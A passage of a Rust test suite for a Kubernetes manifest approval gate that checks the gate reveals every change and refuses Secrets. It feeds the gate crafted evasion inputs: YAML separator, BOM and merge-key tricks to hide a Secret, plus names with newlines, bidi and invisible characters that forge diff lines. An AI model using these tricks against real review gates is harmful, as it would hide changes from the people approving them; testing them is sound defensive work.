        // A Secret that one reading of the manifest could miss.
        ("Secret in items of a ConfigMap", item("2").replacen('{', &format!(r#"{{"items":[{secret_json}],"#), 1)),
        ("empty items", item("2").replacen('{', r#"{"items":[],"#, 1)),
        ("line ends with CR", format!("{b}---\n{secret}").replace('\n', "\r\n")),
        ("separator with comment", format!("{b}--- # x\n{secret}")),
        ("separator with spaces", format!("{b}---   \n{secret}")),
        ("dots", format!("{b}...\n{secret}")),
        ("dots and separator", format!("{b}...\n---\n{secret}")),
        ("a mark and a Secret", format!("\u{feff}{b}---\n{secret}")),
        ("directive", format!("%YAML 1.1\n---\n{b}---\n{secret}")),
        ("json then yaml", format!("{}\n---\n{secret}", item("2"))),
        ("yaml then json", format!("{b}---\n{secret_json}\n")),
        ("json json", format!("{}{secret_json}", item("2"))),
        ("nested lists", format!(r#"{{"apiVersion":"v1","kind":"List","items":[{{"apiVersion":"v1","kind":"List","items":[{secret_json}]}}]}}"#)),
        ("indented separator", format!("{b} ---\n{secret}")),
        ("kind by merge key", "x: &x {kind: Secret}\napiVersion: v1\n<<: *x\nmetadata: {name: s}\n".into()),
        ("Kind in capitals", b.replace("kind:", "Kind: Secret\nkind:")),
        ("kind with a space", secret.replace("Secret", "'Secret '")),
        ("large first document", format!("{}---\n{secret}", value(&"y".repeat(70_000)))),
        // Names.
        ("newline", role("\"a\\napps/v1 Deployment web\"")),
        ("tab", role("\"a\\tb\"")),
        ("bidi", role("\"a\\u202Eb\"")),
        ("quote", role("\"a\\\"b\"")),
        ("slash", role("a/b")),
        ("dots", role("..")),
        ("space", role("'a b'")),
        ("new", role("'a (new)'")),
        ("invisible", role("\"admin\\u200B\"")),
        ("registry", role("'[main]'")),
        ("name A", config("A", "data: {a: EVIL}\n")),
        ("name with underscore", config("a_b", "data: {a: EVIL}\n")),
        ("name with space", config("'a b'", "data: {a: EVIL}\n")),
        ("name with option", config("'-a'", "data: {a: EVIL}\n")),
        ("empty name", config("''", "data: {a: EVIL}\n")),
        ("escaped name", config("'%2e%2e'", "data: {a: EVIL}\n")),
        // A kind without a separate status: an apply can take it away.
        ("status of a new Thing", "apiVersion: example.com/v1\nkind: Thing\nmetadata: {name: t}\nstatus: {a: 1}\n".into()),
        ("a Thing", "apiVersion: example.com/v1\nkind: Thing\nmetadata: {name: t}\n-x: 1\n'': 2\nuid: 3\nbig: 12345678901234567890123\nf: 0.10000000000000002\nmanagedFields: 4\nl: [[1], [], {}, null]\n".into()),
        ("a little more", "apiVersion: example.com/v1\nkind: Thing\nmetadata: {name: t}\n-x: 1\n'': 2\nuid: 4\nbig: 12345678901234567890124\nf: 0.1\nl: [[], [1], {a: {}}, {}]\n".into()),
    ];
    let count = cases.len();
    let mut ends = [0; 3];
    let base = format!("{}---\n{}", deployment("1.0.0", ""), value("'1'"));
    for (what, manifest) in cases {
        // A credential that one case leaves there would make passgate refuse the next one.
        if what != "env renamed to a credential" {
            c.kubectl(&["replace", "-f", "-"], &base).unwrap();
        }
        let end = c.covered(what, &manifest).await;
        let (i, text) = match &end {
            End::Refused(why) => (0, why.clone()),
            End::Nothing => (1, String::new()),
            End::Applied(diff) => {
                assert!(
                    !manifest.contains("EVIL") || diff.contains("EVIL") || diff.len() < 200,
                    "{what}\n{diff}"
                );
                (2, format!("{} lines", diff.lines().count()))
            }
        };
        ends[i] += 1;
        println!("{what}: {} {text}", ["REFUSED", "NOTHING", "SHOWN"][i]);
    }
    println!(
        "{count} manifests: {} refused, {} without a change, {} shown and run",
        ends[0], ends[1], ends[2]
    );
    assert!(ends[2] > 40);
    let secrets = c.kubectl(&["get", "secrets", "-o", "name"], "").unwrap();
    assert_eq!(secrets, "");

    // Two objects for the page and one for the API server, the only such pair that is left. The page
    // cannot say what the second one makes of the first, but nothing of either is missing.
    let two = format!(
        "{}---\n{}",
        new_event.replace("name: e}", "name: f}"),
        old_event("fine").replace("name: e}", "name: f}")
    );
    let (_, r) = c.w.apply(&two).await;
    let page = c.w.open(r["link"].as_str().unwrap());
    let diff = page["diff"].as_str().unwrap();
    for part in [
        "=== v1 Event f (new)",
        "reason\n+ \"fine\"",
        "=== events.k8s.io/v1 Event f (new)",
        "note\n+ \"EVIL\"",
        "action\n+ \"EVIL\"",
    ] {
        assert!(diff.contains(part), "{part}\n{diff}");
    }

    // The status of a kind without a separate one, brought there by somebody else.
    let thing = "apiVersion: example.com/v1\nkind: Thing\nmetadata: {name: s}\n";
    c.kubectl(
        &["apply", "-f", "-"],
        &format!("{thing}status: {{ready: 'yes'}}\n"),
    )
    .unwrap();
    let end = c
        .covered("a status that goes away", &format!("{thing}a: 1\n"))
        .await;
    let End::Applied(diff) = end else {
        panic!("{end:?}")
    };
    assert!(diff.contains("status.ready\n- \"yes\"\n"), "{diff}");
}

/// An apply through the older version takes the fields away that it does not know, and a comparison
/// in that version shows nothing of it.
#[tokio::test]
#[ignore = "needs a throwaway API server: PASSGATE_TEST_APISERVER, _CA and _TOKEN"]
async fn an_older_version_of_a_kind_is_refused() {
    let mut c = Real::new(false).await;
    let gate = |version: &str, team: &str, more: &str| {
        format!("apiVersion: example.com/{version}\nkind: Gate\nmetadata: {{name: g, labels: {{team: {team}}}}}\nspec: {{host: a.example.com{more}}}\n")
    };
    let full = gate(
        "v1",
        "one",
        ", requireLogin: true, allowedNetworks: [10.0.0.0/8]",
    );
    let end = c.covered("a new Gate", &full).await;
    assert!(matches!(end, End::Applied(_)), "{end:?}");

    let older = gate("v1beta1", "two", "");
    let end = c.covered("the older version", &older).await;
    let End::Refused(text) = end else {
        panic!("{end:?}")
    };
    assert!(text.contains("only as example.com/v1"), "{text}");
    // What would have happened.
    let spec = |c: &Real| c.cluster()[&("example.com/v1/Gate".into(), "g".into())]["spec"].clone();
    assert_eq!(spec(&c)["requireLogin"], true);
    c.kubectl(&["apply", "-f", "-"], &older).unwrap();
    assert_eq!(spec(&c), json!({"host": "a.example.com"}));

    // In the version of the policy the page shows such a loss.
    c.kubectl(&["apply", "-f", "-"], &full).unwrap();
    let end = c
        .covered("without the fields", &gate("v1", "two", ""))
        .await;
    let End::Applied(diff) = end else {
        panic!("{end:?}")
    };
    for part in [
        "=== example.com/v1 Gate g\n",
        "spec.requireLogin\n- true\n",
        "spec.allowedNetworks[0]\n- \"10.0.0.0/8\"\n",
    ] {
        assert!(diff.contains(part), "{part}\n{diff}");
    }
}

/// `secret` and `secrets` are also what fields are called that only name a Secret object.
#[tokio::test]
#[ignore = "needs a throwaway API server: PASSGATE_TEST_APISERVER, _CA and _TOKEN"]
async fn references_to_secrets_can_be_approved() {
    let mut c = Real::new(false).await;
    let account = |names: &str| {
        format!("apiVersion: v1\nkind: ServiceAccount\nmetadata: {{name: a}}\nsecrets: [{names}]\nimagePullSecrets: [{names}]\n")
    };
    let volumes = |name: &str, path: &str| {
        deployment("1", &format!("      volumes:\n      - {{name: v, secret: {{secretName: {name}, optional: true, defaultMode: 288}}}}\n      - {{name: p, projected: {{sources: [{{secret: {{name: {name}, items: [{{key: k, path: {path}}}]}}}}, {{configMap: {{name: c}}}}]}}}}\n"))
    };
    for (what, manifest, part) in [
        (
            "one",
            account("{name: x}"),
            "secrets[0] (x).name\n+ \"x\"\n",
        ),
        (
            "two",
            account("{name: x}, {name: z}"),
            "secrets[1, new] (z).name\n+ \"z\"\n",
        ),
        ("volumes", volumes("x", "p"), "secret.secretName\n+ \"x\"\n"),
        (
            "other volumes",
            volumes("z", "q"),
            "secret.secretName\n- \"x\"\n+ \"z\"\n",
        ),
        // The source has no name, so the rest of it is there as well.
        (
            "another path",
            volumes("z", "r"),
            "secret.items[0].key\n  \"k\"\n",
        ),
    ] {
        let end = c.covered(what, &manifest).await;
        let End::Applied(diff) = end else {
            panic!("{what}: {end:?}")
        };
        assert!(diff.contains(part), "{what}: {part}\n{diff}");
    }
}

/// Objects that change in a few hundred steps, some of them made by somebody else.
#[tokio::test]
#[ignore = "needs a throwaway API server: PASSGATE_TEST_APISERVER, _CA and _TOKEN"]
async fn the_page_lists_exactly_what_happens() {
    let steps: usize = std::env::var("PASSGATE_TEST_STEPS").map_or(400, |n| n.parse().unwrap());
    let mut c = Real::new(false).await;
    let mut dice = Dice(steps as u64);
    let mut wanted: BTreeMap<(usize, usize), Value> = BTreeMap::new();
    let (mut ends, mut kinds, mut differences) = ([0; 3], BTreeMap::new(), 0);
    let mut reasons: BTreeMap<String, usize> = BTreeMap::new();
    for step in 0..steps {
        let mut now = wanted.clone();
        let mut manifest = Vec::new();
        for _ in 0..=dice.below(3) {
            let key = (dice.below(KINDS.len()), dice.below(2));
            let object = now.entry(key).or_insert_with(|| make(key));
            for _ in 0..=dice.below(3) {
                alter(&mut dice, key.0, object);
            }
        }
        for (key, object) in &now {
            if wanted.get(key) != Some(object) {
                // As it is, kubectl reads this character only in the first of several objects.
                manifest.push(object.to_string().replace('\u{7f}', "\\u007f"));
            }
        }
        let manifest = manifest.join("\n---\n");
        if step % 8 == 7 {
            // Past passgate and without kubectl's copy, so later requests meet other fields.
            for object in now.values() {
                let _ = c.kubectl(&["replace", "-f", "-"], &object.to_string());
            }
            continue;
        }
        match c.covered(&format!("step {step}"), &manifest).await {
            End::Refused(why) => {
                *reasons
                    .entry(why.split(':').next().unwrap().into())
                    .or_default() += 1;
                ends[0] += 1;
                continue;
            }
            End::Nothing => ends[1] += 1,
            End::Applied(diff) => {
                ends[2] += 1;
                differences += diff.matches("\n- ").count() + diff.matches("\n+ ").count();
                for (title, _) in sections(&diff) {
                    *kinds.entry(header(&title).0).or_insert(0) += 1;
                }
            }
        }
        wanted = now;
    }
    println!(
        "{steps} steps: {} refused, {} without a change, {} shown and run",
        ends[0], ends[1], ends[2]
    );
    println!("{differences} lines removed or added; objects shown: {kinds:?}");
    println!("refused: {reasons:?}");
    assert!(ends[2] * 2 > steps, "{ends:?} {reasons:?}");
    assert!(kinds.len() == KINDS.len(), "{kinds:?}");
}

const KINDS: [&str; 9] = [
    "Deployment",
    "Service",
    "ConfigMap",
    "Role",
    "NetworkPolicy",
    "Ingress",
    "CronJob",
    "HorizontalPodAutoscaler",
    "StatefulSet",
];

fn container(name: &str) -> Value {
    json!({"name": name, "image": format!("{REGISTRY}/team/{name}:1.0.0")})
}

fn make((kind, n): (usize, usize)) -> Value {
    let name = ["one", "two"][n];
    let labels = json!({"app": name});
    let pod = json!({"metadata": {"labels": labels}, "spec": {"containers": [container("web")]}});
    let workload = json!({"selector": {"matchLabels": labels}, "template": pod});
    let (api, spec) = match KINDS[kind] {
        "Deployment" => ("apps/v1", workload),
        "StatefulSet" => ("apps/v1", workload),
        "Service" => (
            "v1",
            json!({"selector": labels, "ports": [{"port": 80, "name": "a"}]}),
        ),
        "ConfigMap" => {
            return json!({"apiVersion": "v1", "kind": "ConfigMap", "metadata": {"name": name}, "data": {}})
        }
        "Role" => {
            return json!({"apiVersion": "rbac.authorization.k8s.io/v1", "kind": "Role",
                "metadata": {"name": name}, "rules": []})
        }
        "NetworkPolicy" => (
            "networking.k8s.io/v1",
            json!({"podSelector": {}, "ingress": []}),
        ),
        "Ingress" => ("networking.k8s.io/v1", json!({"rules": [rule("a", "/")]})),
        "CronJob" => (
            "batch/v1",
            json!({"schedule": "0 0 * * *", "jobTemplate": {"spec": {"template": {"spec":
                {"restartPolicy": "Never", "containers": [container("web")]}}}}}),
        ),
        _ => (
            "autoscaling/v2",
            json!({"maxReplicas": 3, "scaleTargetRef": {"apiVersion": "apps/v1", "kind": "Deployment", "name": name}}),
        ),
    };
    json!({"apiVersion": api, "kind": KINDS[kind], "metadata": {"name": name}, "spec": spec})
}

fn rule(host: &str, path: &str) -> Value {
    json!({"host": format!("{host}.example.com"), "http": {"paths": [{"path": path, "pathType": "Prefix",
        "backend": {"service": {"name": host, "port": {"number": 80}}}}]}})
}

/// Puts an item in, takes one out, or moves or changes one.
fn shuffle(dice: &mut Dice, list: &mut Value, new: impl Fn(&mut Dice) -> Value) {
    if list.is_null() {
        *list = json!([]);
    }
    let all = list.as_array_mut().unwrap();
    let i = dice.below(all.len() + 1);
    match dice.below(5) {
        0 if i < all.len() => drop(all.remove(i)),
        1 if i < all.len() => all.swap(i, 0),
        2 if i < all.len() => all[i] = new(dice),
        3 => all.push(new(dice)),
        _ => all.insert(i, new(dice)),
    }
}

fn texts(dice: &mut Dice) -> Value {
    (0..dice.below(4))
        .map(|_| Value::from(dice.text()))
        .collect()
}

fn alter(dice: &mut Dice, kind: usize, object: &mut Value) {
    if dice.below(5) == 0 {
        let field = *dice.one(&["annotations", "labels"]);
        let value = match field {
            "labels" => dice.one(&["a", "b", ""]).to_string(),
            _ => dice.text(),
        };
        let key = *dice.one(&["note", "example.com/x.y", "a_b", "X"]);
        object["metadata"][field][key] = value.into();
        return;
    }
    let number = dice.below(5);
    match KINDS[kind] {
        "ConfigMap" => {
            let key = *dice.one(&["a", "run.sh", "x-y", "_", "conf.d_x"]);
            let data = object["data"].as_object_mut().unwrap();
            match data.get(key).cloned() {
                Some(_) if number == 0 => drop(data.remove(key)),
                Some(old) => {
                    let new = dice.changed(&old, 0);
                    let new = new.as_str().map_or(new.to_string(), String::from);
                    data.insert(key.into(), new.into());
                }
                None => {
                    let text: Vec<String> = (0..dice.below(6)).map(|_| dice.text()).collect();
                    data.insert(key.into(), text.join("\n").into());
                }
            }
        }
        "Service" => match number {
            0 => {
                object["spec"]["type"] =
                    (*dice.one(&["ClusterIP", "NodePort", "LoadBalancer"])).into()
            }
            1 => object["spec"]["selector"][*dice.one(&["a", "b"])] = "x".into(),
            2 => object["spec"]["sessionAffinity"] = (*dice.one(&["ClientIP", "None"])).into(),
            _ => shuffle(dice, &mut object["spec"]["ports"], |dice| {
                let n = dice.below(4);
                json!({"port": 80 + n, "name": format!("p{n}"), "targetPort": dice.below(3) + 1})
            }),
        },
        "Role" => shuffle(dice, &mut object["rules"], |dice| {
            let mut some = |of: &[&str]| -> Value {
                (0..=dice.below(3))
                    .map(|_| Value::from(*dice.one(of)))
                    .collect()
            };
            json!({"apiGroups": some(&["", "apps", "*"]), "resources": some(&["pods", "configmaps", "x"]),
                "verbs": some(&["get", "list", "*"])})
        }),
        "NetworkPolicy" => shuffle(dice, &mut object["spec"]["ingress"], |dice| {
            let mut from = json!([]);
            shuffle(
                dice,
                &mut from,
                |dice| json!({"podSelector": {"matchLabels": {"a": *dice.one(&["x", "y"])}}}),
            );
            json!({"from": from, "ports": [{"port": dice.below(3) + 1}]})
        }),
        "Ingress" => shuffle(dice, &mut object["spec"]["rules"], |dice| {
            let host = *dice.one(&["a", "b", "c"]);
            let path = *dice.one(&["/", "/x", "/y z"]);
            rule(host, path)
        }),
        "HorizontalPodAutoscaler" => match number {
            0 => object["spec"]["minReplicas"] = (1 + dice.below(3)).into(),
            1 => object["spec"]["maxReplicas"] = (3 + dice.below(3)).into(),
            _ => shuffle(dice, &mut object["spec"]["metrics"], |dice| {
                json!({"type": "Resource", "resource": {"name": *dice.one(&["cpu", "memory"]),
                    "target": {"type": "Utilization", "averageUtilization": 50 + dice.below(4)}}})
            }),
        },
        workload => {
            let spec = match workload {
                "CronJob" => &mut object["spec"]["jobTemplate"]["spec"]["template"]["spec"],
                _ => &mut object["spec"]["template"]["spec"],
            };
            alter_pod(dice, spec);
        }
    }
}

fn alter_pod(dice: &mut Dice, spec: &mut Value) {
    match dice.below(6) {
        0 => {
            let (field, value) = dice
                .one(&[
                    ("serviceAccountName", json!("other")),
                    ("hostNetwork", json!(true)),
                    ("hostNetwork", json!(null)),
                    ("nodeSelector", json!({"a": "b"})),
                    ("terminationGracePeriodSeconds", json!(5)),
                    ("tolerations", json!([{"operator": "Exists"}])),
                ])
                .clone();
            spec[field] = value;
        }
        1 => shuffle(dice, &mut spec["volumes"], |dice| {
            let what = [
                json!({"emptyDir": {}}),
                json!({"emptyDir": {"medium": "Memory"}}),
                json!({"hostPath": {"path": "/"}}),
                json!({"configMap": {"name": "x"}}),
            ];
            let mut volume = dice.one(&what).clone();
            volume["name"] = format!("v{}", dice.below(5)).into();
            volume
        }),
        2 => shuffle(dice, &mut spec["containers"], |dice| {
            let name = *dice.one(&["web", "side", "evil"]);
            container(name)
        }),
        _ => {
            let all = spec["containers"].as_array_mut().unwrap();
            if all.is_empty() {
                return;
            }
            let i = dice.below(all.len());
            let one = &mut all[i];
            match dice.below(6) {
                0 => one["image"] = format!("{REGISTRY}/team/x:{}", dice.below(5)).into(),
                1 => one["command"] = texts(dice),
                2 => shuffle(dice, &mut one["args"], |dice| dice.text().into()),
                3 => one["securityContext"] = json!({"privileged": dice.below(2) == 0}),
                4 => {
                    one["resources"] = json!({"limits": {"cpu": *dice.one(&["1", "500m", "0.5"])}})
                }
                _ => shuffle(dice, &mut one["env"], |dice| {
                    let name = *dice.one(&["LEVEL", "MODE", "a.b-c", "X"]);
                    json!({"name": name, "value": dice.text()})
                }),
            }
        }
    }
}
